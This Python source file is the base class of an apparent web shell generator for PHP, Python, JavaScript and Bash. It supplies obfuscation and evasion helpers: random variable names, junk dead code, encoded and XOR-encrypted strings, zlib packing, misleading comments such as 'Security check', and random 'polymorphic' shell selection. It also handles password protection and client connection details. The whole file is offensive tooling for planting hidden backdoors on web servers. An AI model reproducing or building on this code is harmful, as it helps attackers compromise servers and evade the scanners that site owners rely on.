"""
Base class for all web shell generators with advanced obfuscation.
"""

import base64
import hashlib
import random
import string
import zlib
from abc import ABC, abstractmethod
from typing import Dict, List, Optional


class BaseShellGenerator(ABC):
    """Base class for language-specific shell generators."""

    def __init__(self, password: str, obfuscation_level: int = 2):
        """Initialize generator.

        Args:
            password: Password to protect the shell
            obfuscation_level: 0=none, 1=basic, 2=medium, 3=advanced
        """
        self.password = password
        self.obfuscation_level = obfuscation_level
        self.var_names = self._generate_var_names()
        self.encryption_enabled = False
        self.encryption_method = "aes-gcm"  # aes-gcm, aes-cbc, xor

    def enable_encryption(self, method: str = "aes-gcm"):
        """Enable encrypted communications for this shell."""
        self.encryption_enabled = True
        self.encryption_method = method

    def _generate_var_names(self) -> Dict[str, str]:
        """Generate random variable names for obfuscation."""

        def rand_var():
            length = random.randint(6, 12)
            if random.choice([True, False]):
                return "_" + "".join(
                    random.choices(string.ascii_lowercase + string.digits, k=length)
                )
            else:
                first = random.choice(string.ascii_lowercase)
                rest = "".join(
                    random.choices(
                        string.ascii_lowercase + string.ascii_uppercase + string.digits,
                        k=length - 1,
                    )
                )
                return first + rest

        return {
            "pass": rand_var(),
            "cmd": rand_var(),
            "key": rand_var(),
            "data": rand_var(),
            "result": rand_var(),
            "hash": rand_var(),
            "token": rand_var(),
            "exec": rand_var(),
            "output": rand_var(),
        }

    def _get_password_hash(self, method: str = "md5") -> str:
        """Get hash of password."""
        if method == "md5":
            return hashlib.md5(self.password.encode()).hexdigest()
        elif method == "sha1":
            return hashlib.sha1(self.password.encode()).hexdigest()
        elif method == "sha256":
            return hashlib.sha256(self.password.encode()).hexdigest()
        return hashlib.md5(self.password.encode()).hexdigest()

    def _generate_junk_code(self, language: str = "php", count: int = 3) -> List[str]:
        """Generate junk/dead code for obfuscation."""
        junk = []

        if language == "php":
            templates = [
                f"${self._random_var()} = {random.randint(1000, 9999)};",
                f"${self._random_var()} = '{self._random_string(12)}';",
                f"${self._random_var()} = array({random.randint(1, 100)}, {random.randint(1, 100)});",
                f"if ({random.randint(1, 100)} > {random.randint(101, 200)}) {{ ${self._random_var()} = true; }}",
                f"${self._random_var()} = md5('{self._random_string(8)}');",
            ]
        elif language == "python":
            templates = [
                f"{self._random_var()} = {random.randint(1000, 9999)}",
                f"{self._random_var()} = '{self._random_string(12)}'",
                f"{self._random_var()} = [{random.randint(1, 100)}, {random.randint(1, 100)}]",
                f"if {random.randint(1, 100)} > {random.randint(101, 200)}: {self._random_var()} = True",
                f"{self._random_var()} = __import__('hashlib').md5(b'{self._random_string(8)}').hexdigest()",
            ]
        elif language == "javascript":
            templates = [
                f"var {self._random_var()} = {random.randint(1000, 9999)};",
                f"let {self._random_var()} = '{self._random_string(12)}';",
                f"const {self._random_var()} = [{random.randint(1, 100)}, {random.randint(1, 100)}];",
                f"if ({random.randint(1, 100)} > {random.randint(101, 200)}) {{ var {self._random_var()} = true; }}",
            ]
        elif language == "bash":
            templates = [
                f"{self._random_var()}={random.randint(1000, 9999)}",
                f"{self._random_var()}='{self._random_string(12)}'",
                f"if [ {random.randint(1, 100)} -gt {random.randint(101, 200)} ]; then {self._random_var()}=1; fi",
            ]
        else:
            return []

        return random.sample(templates, min(count, len(templates)))

    def _random_var(self) -> str:
        """Generate a random variable name."""
        length = random.randint(4, 8)
        return "".join(random.choices(string.ascii_lowercase, k=length))

    def _random_string(self, length: int = 10) -> str:
        """Generate random string."""
        return "".join(random.choices(string.ascii_letters + string.digits, k=length))

    def _obfuscate_string(self, s: str, method: str = "base64") -> str:
        """
        Obfuscate a string.

        Returns:
            Tuple of (obfuscated_string, decode_expression_template)
        """
        if method == "base64":
            encoded = base64.b64encode(s.encode()).decode()
            return f"base64_decode('{encoded}')"
        elif method == "hex":
            encoded = s.encode().hex()
            return f"hex2bin('{encoded}')"
        elif method == "rot13":
            encoded = s.translate(
                str.maketrans(
                    "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz",
                    "NOPQRSTUVWXYZABCDEFGHIJKLMnopqrstuvwxyzabcdefghijklm",
                )
            )
            return f"str_rot13('{encoded}')"
        elif method == "reverse":
            encoded = s[::-1]
            return f"strrev('{encoded}')"
        else:
            return f"'{s}'"

    def _xor_encrypt_string(self, s: str, key: Optional[str] = None) -> tuple:
        """
        XOR encrypt string for embedding in code.

        Returns:
            Tuple of (hex_encoded_encrypted, key)
        """
        if key is None:
            key = self._random_string(8)

        result = []
        for i, c in enumerate(s):
            result.append(chr(ord(c) ^ ord(key[i % len(key)])))

        encrypted = "".join(result)
        hex_encoded = encrypted.encode("latin-1").hex()

        return hex_encoded, key

    def _compress_and_encode(self, code: str) -> str:
        """Compress code using zlib and base64 encode."""
        compressed = zlib.compress(code.encode())
        return base64.b64encode(compressed).decode()

    def _split_string(self, s: str, parts: int = 3) -> List[str]:
        """Split string into multiple parts for obfuscation."""
        if len(s) < parts:
            return [s]

        chunk_size = len(s) // parts
        chunks = []

        for i in range(parts - 1):
            chunks.append(s[i * chunk_size : (i + 1) * chunk_size])
        chunks.append(s[(parts - 1) * chunk_size :])

        return chunks

    def _insert_junk_comments(self, code: str, language: str = "php", density: int = 5) -> str:
        """Insert junk comments into code."""
        comments = [
            "// System initialization",
            "// Memory allocation",
            "// Buffer management",
            "// Cache cleanup",
            "// Process handler",
            "// Resource monitor",
            "// State validator",
            "// Configuration loader",
            "// Network handler",
            "// Security check",
        ]

        lines = code.split("\n")
        insert_positions = random.sample(range(len(lines)), min(density, len(lines)))

        for pos in sorted(insert_positions, reverse=True):
            comment = random.choice(comments)
            if language in ["php", "javascript", "c", "go"]:
                lines.insert(pos, f"    {comment}")
            elif language == "python":
                lines.insert(pos, f"    # {comment}")
            elif language == "bash":
                lines.insert(pos, f"# {comment}")

        return "\n".join(lines)

    @abstractmethod
    def generate_basic_shell(self) -> str:
        """Generate a basic shell."""
        pass

    @abstractmethod
    def generate_stealth_shell(self) -> str:
        """Generate a stealth shell with obfuscation."""
        pass

    @abstractmethod
    def generate_advanced_shell(self) -> str:
        """Generate advanced shell with encoding."""
        pass

    @abstractmethod
    def generate_eval_shell(self) -> str:
        """Generate eval-based shell."""
        pass

    @abstractmethod
    def generate_oneliner(self) -> str:
        """Generate one-liner shell."""
        pass

    def generate_polymorphic_shell(self) -> str:
        """Generate a polymorphic shell (random type)."""
        shell_types = ["basic", "stealth", "advanced"]
        shell_type = random.choice(shell_types)

        if shell_type == "basic":
            return self.generate_basic_shell()
        elif shell_type == "stealth":
            return self.generate_stealth_shell()
        else:
            return self.generate_advanced_shell()

    @abstractmethod
    def get_language_name(self) -> str:
        """Get the language name."""
        pass

    @abstractmethod
    def get_file_extension(self) -> str:
        """Get the default file extension."""
        pass

    def get_connection_info(self) -> Dict[str, str]:
        """Get connection information for the client."""
        return {
            "language": self.get_language_name(),
            "password_param": self.var_names["pass"],
            "command_param": self.var_names["cmd"],
            "password": self.password,
        }
